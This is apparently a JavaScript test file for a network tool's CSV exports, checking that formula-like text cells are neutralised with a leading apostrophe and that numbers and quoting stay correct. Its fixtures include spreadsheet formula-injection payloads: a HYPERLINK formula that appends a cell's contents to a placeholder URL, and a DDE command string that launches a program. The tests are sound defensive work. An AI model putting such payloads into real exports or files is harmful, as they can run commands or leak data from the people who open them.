// CSV exports and formula injection (model/csv.ts): text from a model that a spreadsheet would read
// as a formula (= + - @, a tab or a carriage return at the start) starts with an apostrophe in every
// CSV export; numbers stay numbers; quoting follows RFC 4180 as before.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { validate, load, example } from './helpers.mjs';

const CSV = load('model/csv.js');
const A = load('analysis/addressing.js');
const F = load('analysis/failure.js');
const E = load('analysis/expectations.js');
const UA = load('ui/addressing.js');
const US = load('ui/spof.js');
const UD = load('ui/design-checks.js');

const model = (text) => {
  const r = validate.loadModel(text);
  assert.deepEqual(r.errors.map((e) => e.message), [], 'valid');
  return r.model;
};

/** The cells of one CSV line (RFC 4180: quoted cells may hold commas, doubled quotes and line breaks). */
function cells(line) {
  const out = [];
  let i = 0;
  for (;;) {
    let v = '';
    if (line[i] === '"') {
      i++;
      for (;;) {
        const j = line.indexOf('"', i);
        v += line.slice(i, j);
        i = j + 1;
        if (line[i] === '"') {
          v += '"';
          i++;
        } else break;
      }
    } else {
      const j = line.indexOf(',', i);
      v = line.slice(i, j < 0 ? line.length : j);
      i = j < 0 ? line.length : j;
    }
    out.push(v);
    if (i >= line.length) return out;
    i++; // the comma
  }
}

test('text cells: a formula-like start gets an apostrophe; plain text, quotes, commas and line breaks as before', () => {
  for (const [v, want] of [
    ['=1+1', "'=1+1"],
    ['+49 30 1234', "'+49 30 1234"],
    ['-10', "'-10"],
    ['@SUM(A1:A9)', "'@SUM(A1:A9)"],
    ['\tx', "'\tx"],
    ['\rx', `"'\rx"`],
    ['=HYPERLINK("https://example.invalid/?"&A1,"x")', `"'=HYPERLINK(""https://example.invalid/?""&A1,""x"")"`],
    ['=a,b', `"'=a,b"`],
    // unchanged: plain text, and characters that only matter at the start
    ['', ''],
    ['core-sw1', 'core-sw1'],
    ['a = b', 'a = b'],
    ['x-1', 'x-1'],
    ["'quoted already", "'quoted already"],
    [' =leading blank', ' =leading blank'],
    ['a, b', '"a, b"'],
    ['say "hi"', '"say ""hi"""'],
    ['two\nlines', '"two\nlines"'],
    ['cr\rinside', '"cr\rinside"'],
    ['2001:db8::1/64', '2001:db8::1/64'],
    ['Configured model · Entire architecture', 'Configured model · Entire architecture'],
  ]) {
    assert.equal(CSV.csvText(v), want, JSON.stringify(v));
  }
});

test('number cells stay numbers, negative ones too; what is not a finite number is text', () => {
  assert.equal(CSV.csvNumber(0), '0');
  assert.equal(CSV.csvNumber(42), '42');
  assert.equal(CSV.csvNumber(-3), '-3');
  assert.equal(CSV.csvNumber(-2.5), '-2.5');
  assert.equal(CSV.csvNumber(12.345, 1), '12.3');
  assert.equal(CSV.csvNumber(-0.25, 1), '-0.3');
  assert.equal(CSV.csvNumber(2n ** 64n), '18446744073709551616');
  assert.equal(CSV.csvNumber(-5n), '-5');
  assert.equal(CSV.csvNumber(NaN), 'NaN');
  assert.equal(CSV.csvNumber(Infinity), 'Infinity');
  assert.equal(CSV.csvNumber(-Infinity), "'-Infinity");
});

const HOSTILE = '=HYPERLINK("https://example.invalid/?"&A1,"x")';
const HOSTILE_CELL = "'" + HOSTILE;

test('design checks CSV: a formula-like expectation name is neutralised, the other cells are unchanged', () => {
  const text = example('private-house.yaml');
  const name = "name: Guests can't manage the access points";
  assert.ok(text.includes(name));
  const plain = model(text);
  const hostile = model(text.replace(name, `name: '${HOSTILE}'`).replace('name: The laptop resolves names', "name: '-1 + 2'"));
  const before = UD.designCsv(plain, E.evaluateExpectations(plain), false).split('\r\n');
  const after = UD.designCsv(hostile, E.evaluateExpectations(hostile), false).split('\r\n');
  assert.equal(after.length, before.length);
  const row = (lines, id) => cells(lines.find((l) => l.startsWith(id + ',')));
  assert.equal(row(after, 'guest-no-mgmt')[1], HOSTILE_CELL);
  assert.equal(row(after, 'laptop-dns')[1], "'-1 + 2");
  // everything but the two names is what the unchanged model gives
  for (const id of ['guest-no-mgmt', 'laptop-dns']) assert.deepEqual(row(after, id).filter((_, i) => i !== 1), row(before, id).filter((_, i) => i !== 1));
  for (const id of ['laptop-nas', 'tv-control']) assert.deepEqual(row(after, id), row(before, id));
});

test('addressing CSV: a formula-like network label is neutralised; numbers and plain text are unchanged', () => {
  const text = example('private-house.yaml');
  const label = 'label: Internal,';
  assert.ok(text.includes(label));
  const plain = model(text);
  const hostile = model(text.replace(label, `label: "@cmd|' /C calc'!A0",`).replace('label: IoT,', 'label: "+IoT",'));
  const before = UA.addressingCsv(A.addressingOverview(plain), '=context').split('\r\n');
  const after = UA.addressingCsv(A.addressingOverview(hostile), '=context').split('\r\n');
  const head = cells(after[0]);
  const at = (k) => head.indexOf(k);
  const row = (lines, id) => cells(lines.find((l) => cells(l)[at('network_id')] === id));
  assert.equal(row(after, 'internal')[at('name')], "'@cmd|' /C calc'!A0");
  assert.equal(row(after, 'iot')[at('name')], "'+IoT");
  // the context comes from the caller: also a text cell
  assert.equal(row(after, 'internal')[at('context')], "'=context");
  // numbers are written as numbers (no apostrophe), and every other cell is as before
  const r = row(after, 'internal');
  for (const k of ['vlan', 'used', 'size', 'utilization', 'configured', 'unallocated']) assert.match(r[at(k)], /^-?[0-9]+(\.[0-9])?$|^$/, k);
  for (const id of ['internal', 'iot']) assert.deepEqual(row(after, id).filter((_, i) => i !== at('name')), row(before, id).filter((_, i) => i !== at('name')));
  assert.deepEqual(row(after, 'guest'), row(before, 'guest'));
});

test('single points of failure CSV: text cells neutralised, counts stay numbers (negative too)', () => {
  const m = model(example('private-house.yaml'));
  const rows = US.spofRows(m, F.singlePointsOfFailure(m));
  assert.ok(rows.length > 0, 'the example has single points of failure');
  const csv = US.spofCsv(rows, '+ctx').split('\n');
  const head = cells(csv[0]);
  assert.ok(csv.slice(1, -1).every((l) => cells(l)[head.indexOf('context')] === "'+ctx"));
  // a row with formula-like text and negative counts (as no model gives them: the encoder decides by type)
  const fake = { ...rows[0], element: '=1+1', type: '@x', cuts: '-a', relations: '\tb', devicesCut: -1, relationsDown: -2, paths: -5, impact: -3, service: -4, serviceText: '+s', reqs: 0, reqText: 'plain, text' };
  const line = cells(US.spofCsv([fake], 'c').split('\n')[1]);
  assert.deepEqual(line, ["'=1+1", "'@x", "'-a", "'\tb", '-1', '-2', '-5', '-3', '-4', "'+s", '0', 'plain, text', 'c']);
  // null counts (not checked yet) are empty cells, as before
  const unchecked = cells(US.spofCsv([{ ...fake, service: null, reqs: null }], 'c').split('\n')[1]);
  assert.equal(unchecked[head.indexOf('services_unavailable')], '');
  assert.equal(unchecked[head.indexOf('requirements_unsatisfied')], '');
});

test('text cells: a formula start after a semicolon is neutralised too (spreadsheets whose list separator is ";")', () => {
  for (const [v, want] of [
    ['x;=1+1', "x;'=1+1"],
    ['a;+b;-c;@d', "a;'+b;'-c;'@d"],
    ['a;\tb', "a;'\tb"],
    ['=a;=b', "'=a;'=b"],
    ['x;=a,b', `"x;'=a,b"`],
    ['a; =b', 'a; =b'],
    ['a;b', 'a;b'],
    ['2001:db8::1;10.0.0.1', '2001:db8::1;10.0.0.1'],
  ]) assert.equal(CSV.csvText(v), want, JSON.stringify(v));
});
